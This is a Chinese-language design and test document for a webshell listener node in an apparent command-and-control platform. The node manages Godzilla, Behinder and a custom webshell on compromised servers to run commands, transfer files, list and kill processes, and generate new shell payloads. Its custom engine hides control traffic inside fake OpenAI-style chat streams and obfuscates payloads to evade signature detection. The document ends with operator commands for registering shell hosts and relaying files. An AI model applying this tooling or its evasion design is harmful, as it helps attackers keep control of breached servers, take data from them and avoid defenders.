# 与 master 的通讯设计（webshell 监听器）

> 本文是「这个节点怎么接玄同 master」的完整说明：接口面、任务目录、能力声明、
> 文件中继、路由台账、错误语义，以及实机验证记录。
> 事实来源：仓库根 `sdk/spec/rpc/listenerworker.md`、`sdk/docs/rpc-spec.md`、
> `sdk/ai/master-contract.md`，以及 192.0.2.10 上部署的 master/fileworker 源码。
>
> 文中地址统一用 RFC 5737 文档地址（`192.0.2.0/24`），口令 / 密钥 / 主机名 / 数据面路由
> 均为占位符，与真实环境无关。

## 0. 一句话

**master 看到的必须是一个标准监听器节点**：19 个 RPC、10 个必需方法、任务目录与
内置 HTTP 监听器完全一致；差别只在「谁来执行」——master 下发 `0xA1/0xA2/0xA4/0xA5/`
`0xA6/0xA7/0xA9/0xAA/0xB0/0xB1/0xB2`（加 `0x001/0x002`），节点把它翻译成哥斯拉的
`execCommand/getFile/bigFile*/newDir/moveFile/deleteFile` 或目标机命令。

## 1. 通讯拓扑

```
            master（192.0.2.10:8080）
                  │ gRPC 单向调用（Bearer <16 位 access_key>），用完即关
                  ▼
   webshell-listener（:7980，本节点）
      ├─ store/  主机台账（凭据只存本地，0600）
      ├─ files/  文件节点路由台账（只有地址 + 随机路由，无凭据）
      └─ engines/godzilla ──HTTP──▶ webshell（PHP / Java / C# / ASP）
                                  ▲
   文件节点数据面（192.0.2.10:27003）───┘ 0xA5 拉取 / 0xA6 推送，由监听器代后门完成
```

三条硬约束（来自 `master-contract.md`）：

1. 节点启动不联系 master，没有注册、没有心跳、没有长连接；
2. 每次调用都重新拨号，节点必须随时可接受并发只读调用；
3. 业务失败一律 `ok=false + message`，**绝不能**用 `Unavailable/Internal`（会被判离线）。

## 2. 身份与元数据

| 项 | 取值 | 说明 |
|---|---|---|
| `kind` | `listener` | 固定，决定 master 走 `ListenerWorkerService` |
| `spec` / `protocol` | `webshell/v1` | 自声明协议标识，格式 `^[a-z][a-z0-9-]{1,15}/v[0-9]{1,3}$` |
| `name` | `webshell-listener` | 台账按 `(kind,name)` 幂等 |
| `meta_json.public_addr` | 本机出口 IP + gRPC 端口 | **必填**（缺它 workercheck 判不合规）；SDK 的「配置优先」语义会让 `Options.PublicAddr` 失效，所以启动时会把空值补进配置文件 |
| `meta_json.extra` | `engines / task_types / file_relay=listener / file_nodes / sleep_time=1` | 只展示，master 不解析 |
| `features` | `console_v1`、`host_command_v1`、`builder_v1` | 与实现一一对应，SDK 启动期校验 |

## 2.1 主机信息回填（`HostInfoMsg` 的六行）

master 主机详情页要的字段与来源（前端 `api/normalize.js::hostView`）：

| 页面行 | `HostInfoMsg` | 来源 |
|---|---|---|
| 主机名 | `hostname` | basics 的 `COMPUTERNAME` / `SERVER_NAME` → 否则 `hostname` 命令 |
| 主机本地 IP | `local_ip` | basics 的 `LOCAL_ADDR` / `SERVER_ADDR` → 否则 `hostname -I`（Linux）/ `ipconfig`（Windows） |
| 出口 IP | `remote_ip` | 我们实际拨的马地址；地址是 `127.0.0.1`/`localhost`（同机）时回落成主机 IP |
| 运行账户 | `username` | basics 的 `CurrentUser` → 否则 `whoami` |
| 操作系统 | `os_version` / `cpu` | `OsInfo` / `ProcessArch`（架构归一成 `x64`/`x86`/`arm64`） |
| PID | `current_process` | 「谁在监听这个马的端口」：Linux `ss -ltnp`、Windows `netstat -ano` → `w3wp/httpd/php` |

**basics 全键解析**：各语言给的基础信息字段差异很大（PHP 十来个、ASP 会把整份
ServerVariables 与环境变量吐出来），所以 `getBasicsInfo` 的 `Key : Value` 全部收下
（再加 ASP 的 `KEY=VALUE` 环境行），只要求至少命中一个已知键，避免把噪声当信息。

**探测时机**（`bridge/probe.go`）：

- 启动时**同步**补探一轮（`BootProbe`，gRPC 起来之前），冷启动后的第一次列表就有
  完整字段 + 正确在线状态；
- 主机信息超过 10 分钟（`_probed` 时间戳）或主机仍标离线时，`GetHostInfo` 顺手重探；
- 每次任务执行完也刷一次；控制台 `info <host_id>` 强制重探。

**在线语义**：webshell 没有心跳，「在线」= 刚才那条命令通了。节点重启后内存态清空，
所以靠上面这轮补探把状态刷回来；`sleep_time` 仍是 1 秒（master 侧模拟）。

**已知边界（IIS 经典 ASP）**：ASP 以 IUSR 跑，`whoami`/`tasklist`/`netstat` 都会被拒
（`错误: 拒绝访问。`），所以 ASP 主机给不出运行账户与 PID——这里选择留空显示 `-`，
而不是拿错误文本或 `%USERNAME%=SYSTEM` 冒充。

## 3. 方法面

必需 10 个全部实现；可选实现 `ListHostsPaged`、`ConsoleExec`、`HostExec`、
`GetBuilderMenu` / `GeneratePayload`（Builder）。**只有横向链路四方法保持未实现**。

| 方法 | 本节点行为 |
|---|---|
| `ListHosts` / `GetHostInfo` | 台账全量（含离线）；不存在返回 `nil,nil` |
| `RemoveHost` / `SetHostRemark` / `ClearTaskResults` | 幂等；备注空串即清空 |
| `SendCommand` | 先落任务日志（凭据段脱敏）→ 返回稳定 `task_id` → 后台按主机串行执行 |
| `GetTaskResults` | `task_time desc, id desc`；支持 `task_id/type/time/limit/offset` 过滤 |
| `GetFileDir` | 只读 0xA4 缓存，格式见 §5.2；未命中 `ok=false`（master 会自动补发 0xA4） |
| `ModConfig` | 只记录（webshell 没有回连概念） |
| `ListHostsPaged` | 关键字（ID/地址/备注/主机名/账户）+ 在线状态过滤，统计按过滤后口径 |
| `ConsoleExec` | `gsl-host-add` / `bx-host-add` / `xt-host-add`（**按引擎分流**：godzilla 要 pass+key+加密器，behinder 只要口令（密钥自动 `md5(pass)[:16]`），xuantong_webshell 只要 16 位线协议密钥）/ `host-list`/`host-rm`/`exec`/`ls`/`cat`/`put`/`get`/`close`/`filenode-*/relay` |
| `HostExec` | `shell`（RawArgs）、`execute`、`ls`、`push`，全部翻译成既有任务类型 |
| `GetBuilderMenu` / `GeneratePayload` | 五段式菜单（哥斯拉 14 加密器 / 冰蝎 6 种马）+ 模板生成 + 经 `push_grants` 推文件节点 trojan 桶 |
| 横向四方法 | 未实现 → `UNIMPLEMENTED`（webshell 没有常驻进程与出站能力，不做假声明） |

## 4. 任务目录（与 master 逐字对齐）

| 类型 | master 下发的 content | 本节点做什么 | 成功结果 |
|---|---|---|---|
| `0x001` | 空 | 置主机离线 + 关闭会话（webshell 无进程可退） | 说明文案（见 §4.3） |
| `0x002` | 秒数 | 记录到 `_sleep_req`，不改 `sleep_time` | 说明文案（见 §4.3） |
| `0xA1` | 命令行 | `execCommand` | `命令执行成功!\n<输出>` |
| `0xA2` | 空 | `ps -eo` / `wmic` 采集 → v2 快照写 `process_json` | `进程获取成功！` |
| `0xA4` | 目录路径 | `getFile` | `读取成功！` + 写目录缓存 |
| `0xA5` | `数据面地址\|拉取凭据\|落地文件名\|目标目录` | 监听器 PULL → 分片写入 webshell | `上传成功！` |
| `0xA6` | `数据面地址\|推送凭据\|目标文件路径` | 监听器分片读 webshell → PUSH 到文件节点 | `下载成功！` |
| `0xA7` | 文件/空目录路径 | `deleteFile`，失败再 `rmdir/rd` | `文件：<p> 删除成功！` |
| `0xA9` | `目标路径,压缩包名` | POSIX `zip -rq`（空目录补空包）/ Windows COM `CopyHere` | `压缩文件成功，保存到：<p>` |
| `0xAA` | PID | `kill -9` / `taskkill /F /PID` | `已终止进程 PID <n>（<name>）` |
| `0xB0` | `旧路径,新路径` | 引擎 `moveFile`（原生） | `文件重命名成功！` |
| `0xB1` | 完整目录路径 | 引擎 `newDir`（原生） | `创建目录成功！` |
| `0xB2` | `程序路径\|参数` | 直接执行（Windows 经 cmd） | `执行成功!\n<输出>` |

结果文案刻意与内置后门一致（`core/fileopt.go`、`core/cmd.go`、`core/process.go`、
`core/exec_file.go`），这样 master 前端的提示、审计与操作员习惯都不用改。

未识别的类型：入队 → 结果回报 `不支持该功能`（`beaconsdk.UnsupportedNotice`），
**不拒收、不静默丢弃**。结构性做不到的六类（`0xA3` 克隆、`0xA8` 插件、`0xB3` 终端、
`0xB4` 注入、`0xB5` 转发、`0xB6-B9` 横向与令牌）都落到这里，如实说不支持。

### 4.1 任务内容只读不写

- `content` 原样入内存执行，落日志前只做**凭据脱敏**（0xA5/0xA6 第 2 段 → `***`）；
- `GetTaskResults` 回给 master 的也是脱敏版，与 master 侧 `pkg/taskredact` 同口径；
- 凭据不写 hosts.json、不写系统日志、不进 `meta_json`。

### 4.2 执行预算

命令 60s；文件中继 30min（按类型分级，`timeoutFor`）。任务仍按主机串行，避免同一
webshell 会话被并发打乱。

### 4.3 两个语义不适用但必须收敛的类型

webshell 是一段被 HTTP 调用的脚本，没有常驻进程，所以：

- `0x001`（退出）：关闭会话 + 把台账置离线，并回一句说明。**不能**在任务结束后被
  `Touch(true)` 翻回在线——那样「下线」等于没执行（`runTask` 里对 `TaskExit` 跳过
  置在线）。下一次探测（`GetHostInfo` 过期 / `BootProbe`）会重新连上并恢复在线，
  因为马文件还在，这是事实，不粉饰。
- `0x002`（心跳间隔）：记录请求值到 `_sleep_req` 供审计，但**不改**
  `HostInfoMsg.sleep_time`（master 用 1 秒推导凭据 TTL 与刷新节奏，改了会让文件
  凭据有效期错乱）。回复里明确说明「不生效」。

## 5. 主机能力声明（caps）

`HostInfoMsg.caps` 是 master 的**下发门控**，缺失即 fail-closed：

```
exec,dir,download,upload,file_cred_v1,file_proto_v2,proc_list_v2,proc_kill_v1
```

- 前四项是基础操作；
- `file_cred_v1` / `file_proto_v2` 描述的是「0xA5/0xA6 下发后能成功」。本节点由
  监听器代替后门完成凭据握手与 v2 帧，因此只要引擎实现了分片文件面
  （`engines.FileStreamer`）就声明——`capsOf()` 按引擎自述能力拼装，不写死；
- `proc_list_v2` / `proc_kill_v1` 描述 0xA2 / 0xAA。进程表靠 `ps -eo`（Linux）或
  `wmic … /format:csv`（Windows，回落 `tasklist`），杀进程靠 `kill -9` / `taskkill`。
  **经典 ASP（IIS 的 IUSR）不声明**：实测 `whoami` / `tasklist` 都被拒，
  声明了只会让 master 摆出点不动的入口（`processCapable()` 判定）。
- `sleep_time` 固定 `1`：webshell 没有心跳，凭据 TTL（`credentialTTL`）与刷新节奏
  都由它推导，设 1 秒即「立即可取件」。0x002 请求的值只记 `_sleep_req`，不改它。

## 6. 文件传输：监听器中继（本设计的核心）

### 6.1 为什么中继

平台原设计是后门直连文件节点数据面（`FSClient` 跑在植入体里）。webshell 做不到：
它只是一段被 HTTP 调用的脚本，没有出站能力、没地方放数据面客户端、也不能常驻。
于是把这一段搬到监听器：

```
0xA5 投递：文件节点 ──PULL（凭据握手 + 统一帧）──▶ 监听器 ──分片写入──▶ webshell
0xA6 回传：webshell ──分片读取──▶ 监听器 ──PUSH（统一帧）──▶ 文件节点
```

对 master 完全透明：它照样只 `GrantTransfer` 铸一次性凭据、把 `地址|凭据|…` 拼进
任务内容，字节流照样不经 master。**唯一差别是路由**：内置后门把数据面路由写死在
编译期产物里，而任务内容里没有路由段。

### 6.2 路由台账（`node-data/filenodes.json`）

| 下标 | 用途 |
|---|---|
| 0 / 1 / 2 | WS 拉取 / 插件拉取 / WS 推送（本节点不用） |
| **3** | **HTTP 拉取（0xA5）** |
| **4** | **HTTP 推送（0xA6）** |
| 5 / 6 | stage / 保留 |

登记方式（任选）：

1. 节点控制台：`filenode-add <host:port> <route0,route1,...,route6> [备注]`
   —— 顺序与文件节点 `config.json` 的 `routes` 数组逐条对应，也可以只给两条
   （`pull,push`，会自动落到下标 3/4）；
2. 直接编辑 `node-data/filenodes.json`（格式同文件节点 config）；
3. 任务内容第 5/4 段若带以 `/` 开头的路由，则**临时覆盖**台账（additive 兼容）。

查不到路由 → 业务失败并给出可操作提示，不猜、不扫（错误路径会命中伪装页，猜不出来）：

```
未登记文件节点 1.2.3.4:27003 的数据面路由：请在节点控制台执行
filenode-add 1.2.3.4:27003 <route0,...,route6>（顺序同文件节点 config.json 的 routes 数组）
```

### 6.3 0xA5 投递流程

1. 解析四段；查 `routes[3]`；
2. `beaconsdk.NewFSClient(addr, route)` → `Handshake(cred, pull)` → `TotalSize()`；
3. `PullObject` 拉到 `node-data/tmp/<task_id>.part`（临时文件，任务结束即删）；
4. `PrepareUpload`（见 6.5）→ 按 `ChunkLimit` 从偏移 0 起分片 `UploadChunk`；
5. 删除临时文件，结果 `上传成功！`。

失败文案：`文件节点握手失败：…` / `文件投递失败：…`（与内置后门同构）。

### 6.4 0xA6 回传流程

1. 解析三段；查 `routes[4]`；
2. `FileSize` 取远端长度；`0` 字节直接拒绝（`目标文件：… 是一个空文件，无法下载`）；
3. `Handshake(cred, push)`；
4. `PushObject` 的 `io.Reader` 由 **`hostFileReader`** 实现：推送端每读一块，就向
   webshell 要一块（`DownloadChunk`），**字节不落本地盘**；
5. 结果 `下载成功！`；文件节点按凭据绑定类别登记到 `sync` 桶。

### 6.5 引擎分片接口（`engines.FileStreamer`）

```go
FileSize(ctx, path) (int64, error)
ReadChunk(ctx, path, off int64, n int) ([]byte, error)
WriteChunk(ctx, path, off int64, data []byte) error
PrepareUpload(ctx, path) error   // ASP 需要预建文件；其余空操作
ChunkLimit() int                 // ASP 128 KiB；PHP/Java/C# 1 MiB
```

- 哥斯拉侧走 `bigFileDownload`（`mode=fileSize|read`）与 `bigFileUpload`；
- **ASP 坑**：`bigFileUpload` 是 `LoadFromFile+SaveToFile`，目标不存在会报「文件无法
  被打开」，且 IIS 经典 ASP 的 `AspMaxRequestEntityAllowed` ≈200KB（1MB 片会 413）。
  所以 `PrepareUpload` 先 `FileSize` → 非空则删、不存在则 `NewFile`，片长降到 128 KiB；
- 这是**可选接口**：一句话后门这类只有命令的引擎不必实现，`caps` 也就不会声明文件能力。

## 7. 错误语义对照

| 场景 | 返回 | master 行为 |
|---|---|---|
| 主机不存在 / 队列不可用 / 路由未登记 / 凭据失效 | `ok=false + 可读 message` | 展示业务失败，**节点保持在线** |
| 主机离线（任务执行失败） | 任务结果 `ERR: …`，台账置 offline | 主机列表显示离线 |
| 可选方法未实现 | gRPC `UNIMPLEMENTED` | 走降级路径，不写离线原因 |
| 错误 access_key | `UNAUTHENTICATED` | 添加失败/按离线处理 |

## 8. 实机验证（2026-12-12）

环境：master `192.0.2.10:8080`；文件节点 `file-final`（RPC :7920，数据面 :27003）；
webshell：`192.0.2.10:8888/shell.php`（PHP 8.5，root）、`192.0.2.11/asp_base64.asp`（Win7 IIS ASP）、
`192.0.2.11/c_shell.aspx`（Win7 IIS C#）。节点以 `webshell/v1` 注册进 master（127.0.0.1:7980）。

| 用例 | 结果 |
|---|---|
| `workercheck -kind listener` | **合规（L2）**：鉴权、身份、能力清单、19 个方法全过 |
| master 添加节点 | ✅ 台账 `spec=webshell/v1`，`meta_json` 含 `public_addr/protocol` |
| `/c2/cmd` → `shell hostname; id` | ✅ `命令执行成功!\ndev\nuid=0(root)…` |
| `/c2/getfilelist` 刷新 + 读缓存 | ✅ `[[],["relay_a5.bin*3.01 MB*RW"]]`（前端 parseHostDir 可直接渲染） |
| `/c2/uploadtohost` 0xA5（1 536 099 B） | ✅ `上传成功！`，落地 md5 与源一致 |
| `/c2/downfileonhost` 0xA6（同文件） | ✅ `下载成功！`，`sync` 桶新增 `master_a5.bin 1.46 MB`，取回 md5 一致 |
| 主机信息回填 | ✅ 主机名 `lab`、账户 `root`、`x64`、本地 IP、PID `<php-pid>`（真实 `php -S` 进程）、出口 IP；冷启动第一屏即完整 |
| Windows 主机 | ✅ C# 目标：`LAB-PC` / `DefaultAppPool` / `192.0.2.11` / PID `2488`（`w3wp.exe`）；ASP 目标受 IUSR 限制，账户与 PID 留空 |
| 任务日志 | ✅ 内容回显为 `地址|***|…`，凭据不落盘 |
| 0xA5 → ASP 目标（614 733 B，128 KiB×5 片） | ✅ 预建文件 + 小分片，md5 一致 |
| 0xA5 → PHP 目标（3 158 073 B，1 MiB 分片） | ✅ md5 一致 |
| 0xA6 段流式中继（2 097 929 B） | ✅ 不落盘直推，md5 一致 |

### 8.1 补齐 0xA2/A7/A9/AA/B0/B1/B2 + Builder（同日第二轮）

| 用例 | 结果 |
|---|---|
| `workercheck` 复检 | ✅ 合规（L2）；只剩 4 个横向方法 DEGRADED，`GetBuilderMenu`/`GeneratePayload` 转 PASS |
| 能力清单 | ✅ 15 → **28** ops，`features` 加 `builder_v1`（对内置 `http-final` 的 43 ops 覆盖 65%） |
| `0xA2`（PHP/Linux） | ✅ `进程获取成功！`；`format=v2`、245 条、`process_at` 真实毫秒，`caps` 含 `proc_list_v2` |
| `0xA2`（Win7/C#） | ✅ `wmic /format:csv` 47 条；无路径的进程不再把 name 塞进 path |
| `0xB1` 建目录 | ✅ 新建 / 已存在（`文件或目录已经存在！`）两个分支；Windows 走原生 `newDir` |
| `0xB0` 重命名 | ✅ 原生 `moveFile`；同名预检 `目标目录存在同名文件…` |
| `0xA7` 删除 | ✅ 文件 / 空目录（PHP 的 `unlink` 删不掉目录 → 补 `rmdir`）/ 不存在（明确报不存在） |
| `0xA9` 压缩 | ✅ Linux `zip -rq`；空目录回落 22 字节空 ZIP；Win7（无 .NET 4.5）改 Shell.Application `CopyHere` |
| `0xB2` 执行程序 | ✅ `/bin/echo` 成功、`/bin/false` 回落「非零退出码」；Windows 经 `cmd.exe /c` |
| `0xAA` 杀进程 | ✅ Linux `已终止进程 PID 112390（sleep）`；Windows 通道用 `taskkill.exe` 验证（`/?` 与 `/IM ping.exe` 均通） |
| `0x001` 退出 | ✅ 台账转离线，且不被任务收尾翻回在线；下次探测恢复（马还在，不粉饰） |
| `0x002` 睡眠 | ✅ 记录 `_sleep_req`，明确回「不生效」 |
| Builder 菜单 | ✅ `builder-menu/v1`，14 载荷 / 2 编译选项 / 2 系统 / 2 架构，`workersdk.ValidateBuilderMenu` 通过 |
| Builder 生成（PHP） | ✅ `shell.php 877 B`，sha256 与文件节点落盘一致；**把产物投到站点根后能连、0xA1/A2/A4 全通** |
| Builder 生成（JSPX / ASHX / ASP） | ✅ `shell.jspx 2.69 KB`、`shell.ashx 1.73 KB`、`xor.asp 1.74 KB` |
| Builder 参数校验 | ✅ ASMX 非标识符口令、非法载荷、空格口令都被拦（`ok=false` + 可读原因） |

**Windows 侧三个真坑**（都是实测踩出来的，写进代码注释）：

1. 哥斯拉 C# 马**不走 shell**：`Process.Start(cmdlines[0])`，`mkdir/dir/rd/move` 这些
   内建命令必须挂 `C:\Windows\System32\cmd.exe /c`；
2. `cmd.exe` 不认 `C://dir//file` 这种正斜杠写法（master 的建目录内容会是混合分隔符），
   下发前统一 `winPath()` 归一反斜杠；
3. PowerShell 在 IIS 下**不读 stdin 会一直挂住**，必须 `< nul`；且 Win7 自带 .NET 4.0
   没有 `System.IO.Compression.FileSystem`，压缩改用 `Shell.Application.CopyHere`。

### 8.2 冰蝎（Behinder）引擎（同日第三轮）

环境同上：master `192.0.2.10:8080`；冰蝎马部署在 `192.0.2.10:8888/bh.php`（PHP 8.5）、
`192.0.2.10:8090/bh.jsp`（Tomcat 9 / JDK 21，java9 变体）、`192.0.2.11/bh.aspx`、`192.0.2.11/bh.asp`（Win7 IIS 7.5）。

| 用例 | 结果 |
|---|---|
| 引擎注册 | ✅ `engines.Register`（`behinder`），节点 `meta_json.extra.engines` 含 `behinder` |
| add 指令分流 | ✅ `gsl-host-add <addr> <pass> <key> [codec] [remark]`（哥斯拉）；`bx-host-add <addr> <pass> [lang] [remark]`（冰蝎，lang 缺省按后缀推断）；`xt-host-add <addr> <key16> [lang] [remark]`（玄同，见 §8.3） |
| 参数校验 | ✅ 冰蝎只给口令即可（密钥 = `md5(pass)[:16]`，落进 `hosts.json`）；哥斯拉少密钥直接报用法 |
| 主机台账 | ✅ 4 台冰蝎主机在线，`code_type` = `behinder:php` / `behinder:jsp` / `behinder:aspx` / `behinder:asp` |
| 命令执行 | ✅ php/jsp/aspx/asp 四台全通：php `uid=0(root)`、jsp `uid=0(root)`、aspx `iis apppool\defaultapppool`、asp（Windows 上 `id` 不存在，如实回系统错误） |
| 主机信息 | ✅ 主机名 / 账户 / 系统 / 架构 / 本地 IP / PID / 当前目录 / 网站根 八项齐全（ASP 的账户由上层 `whoami` 补） |
| 文件面 | ✅ php：300 000 B 写入 + 读回 md5 一致；jsp：300 000 B（46KB×7 片）md5 一致；aspx：300 000 B（create+append）md5 一致；asp：300 000 B md5 一致 |
| 目录 / 建目录 / 重命名 / 删除 | ✅ 四语言全通（aspx 走官方 FileOperation.dll 的 list/createDirectory/rename/delete） |
| 0xA5 投递（master 编排） | ✅ 300 000 B 从文件节点 `temp` 桶拉取并落地，md5 一致 |
| 0xA6 回传（master 编排） | ✅ 300 000 B 推回 `sync` 桶，md5 一致 |
| 平台链路 | ✅ master「节点控制台」`/api/v1/c2/worker/console` → `host-list` 同屏列出哥斯拉与冰蝎两类主机；`/api/v1/c2/cmd` → `shell …` 在冰蝎主机上返回真实输出 |

**冰蝎侧的真坑**（已写进代码注释与 COVERAGE §8.3）：PHP 马的 `func|code` 入口约定、
经典 ASP 的 ADODB.Stream BOM/`MidB` 退化/`SaveToFile` 需先建文件/MSXML 的 `77u/` 前缀、
ASPX 官方 DLL 的文件句柄与双层 base64、ASP 参数是文本通道、ASP 逐字节异或要分片。

### 8.3 xuantong_webshell 引擎（LLM 对话流量伪装，同日第四轮；12-12 v2 混淆版）

第三套引擎，也是玄同独有的后门协议：把整条 HTTP 通道伪装成 **OpenAI 风格流式对话**
（JSON chat 请求 + `text/event-stream` 响应），指令藏在最后一条 user 消息 content 里
（base64 字符表上的 6 位符号流密码，`x2` 帧版本），结果藏在 `delta.content` 片段里；
解不开时回普通英文对话。生成期在 `engines/xt/payload/` 里做标识符随机化、字符串编码
与垃圾代码注入，产物不含哥斯拉 XOR/loader 特征。完整设计见
[docs/xuantong-webshell.md](docs/xuantong-webshell.md)。

| 用例 | 结果 |
|---|---|
| 控制台指令拆分 | ✅ `host-add` 拆成 `gsl-host-add` / `bx-host-add` / `xt-host-add` 三条，旧指令与别名移除（`help` 列出 17 条命令） |
| 引擎注册 | ✅ `engines.Register`（`xuantong_webshell`），`meta_json.extra.engines` 含 `xuantong_webshell` |
| add 分流 | ✅ `xt-host-add <addr> <key16> [lang] [remark]`：缺 key / 长度不对 / 带口令都在 add 阶段报错；lang 缺省按 `.php/.jsp/.jspx/.aspx/.ashx/.asp` 推断 |
| 四语言载荷 | ✅ 部署靶机 A PHP（chat.php）、靶机 A Tomcat（chat.jsp）、靶机 B IIS（chat.aspx / chat.ashx / chat.asp），`code_type`=`xuantong_webshell:php|jsp|aspx|asp`，全部在线 |
| 命令执行 | ✅ 四语言全通：Linux `root@lab`、Win7 `iis apppool\defaultapppool` |
| 主机信息 | ✅ 主机名 / 账户 / 系统 / 架构 / 本地 IP / PID / 当前目录 / 网站根 八项齐全 |
| 目录 / 进程 | ✅ `0xA4` 列目录（Linux + Win7 wwwroot）、`0xA2` 进程快照刷新 |
| 文件面 | ✅ `0xA5`/`0xA6` 各 496 B：PHP / ASPX / ASP 三平台落地与回传成功（Aspx 用临时文件校验 496 B） |
| 原生文件操作 | ✅ `0xB1` 建目录（aspx 与 php）、`0xA9` 压缩（php） |
| Builder | ✅ 菜单 `xt_php/jsp/aspx/asp` 生成即随机混淆；REST 生成 9977/12976/13095/19044 B（每次浮动），产物部署到五个入口后 `xt-host-add` + `exec` 全通 |
| 合规 | ✅ `workercheck` 结论 L2（ConsoleExec/HostExec/Builder PASS，横向 4 方法按设计 UNIMPLEMENTED） |

**玄同侧的真坑**（已写进 `engines/xt/payload/assets/asp.txt` 注释与文档）：
CP936 上 VBScript 的 `Chr/Asc` 对 0x81-0xFE 会映射成非法字符（`Asc` 回 63）→ 载荷统一
`ChrW/AscW`；字节串转换继续用 `ADODB.Stream` iso-8859-1；IIS 的 IUSR 无 Temp 写权限 →
经典 ASP 命令执行改用 `WScript.Shell.Exec`；Win7 站点目标框架较老 → C# 不用
`Environment.Is64BitProcess`（改 `IntPtr.Size`）；ASHX 的 `<% %>` 代码必须包进
`ProcessRequest` 方法。

---

## 9. 尚未实现（已知边界）

结构性做不到的六类，**明确不声明、如实回「不支持该功能」**，不做假入口：

| 项 | 原因 |
|---|---|
| `0xA3` 进程克隆 / `0xB4` 注入 | 需要内存映像与 shellcode 注入能力，webshell 是解释器脚本 |
| `0xA8` 插件加载 | 无内存加载插件语义（不声明 `plugin.load`） |
| `0xB3` 终端 / `0xB5` 端口转发 | 需要后门主动出站建流；webshell 只能被动响应 HTTP |
| `0xB6`/`0xB7`/`0xB8`/`0xB9` 横向与令牌 | 需要父级常驻中继与 Windows 令牌操纵 |
| 横向四方法（`CreateLateralLink` 等） | 同上；SDK 对未实现接口回 `UNIMPLEMENTED` |

已知小边界：

| 项 | 说明 |
|---|---|
| Windows 路径含空格 | 命令类操作（zip/execute）因马的参数拆分不保引号，含空格路径可能失败；原生的建目录/重命名/删除仍可用 |
| 经典 ASP 主机 | IUSR 下 `whoami/tasklist` 被拒，故不声明 `proc_*`，账户/PID 显示 `-` |
| Win7 C# 主机的后台进程 | `start /b` 之类会把子进程 stdout 挂在响应流上，导致该次请求超时（内置后门同样），非本节点缺陷 |

## 10. 运维速查

```bash
# 首次部署：初始化配置与接入密钥（key.txt）
./webshell-listener -c ./listener.json --init
# 端口与对外地址（7970 常被内置 tcp-final 占用，这里用 7980）
vi ./listener.json   # rpc_listen / public_addr

# 登记文件节点路由（0xA5/0xA6 必需）
# 控制台：filenode-add 192.0.2.10:27003 /abcdefgh/a,/abcdefgh/b,...,/abcdefgh/g

# 添加 webshell 主机（控制台，按引擎三选一）
# gsl-host-add http://192.0.2.10:8888/shell.php 'pass' CHANGE_ME_KEY PHP_XOR_BASE64 备注
# bx-host-add  http://192.0.2.10:8888/bh.php 'pass' php 冰蝎PHP      # 密钥自动 md5(pass)[:16]
# xt-host-add  http://192.0.2.10:8888/chat.php abcdef0123456789 php 玄同   # 16 位线协议密钥

# 联调工具（不经 master 直接验证中继）
tools/fsctl    -rpc 127.0.0.1:7920 -key <fileworker_key> grant pull file <key> a.bin
tools/relaycli -url http://127.0.0.1:8888/shell.php -pass 'pass' -key CHANGE_ME_KEY \
    -fs-addr 192.0.2.10:27003 -fs-routes '<7 条路由>' \
    -task 0xA5 -content '192.0.2.10:27003|<凭据>|a.bin|/tmp/'
```
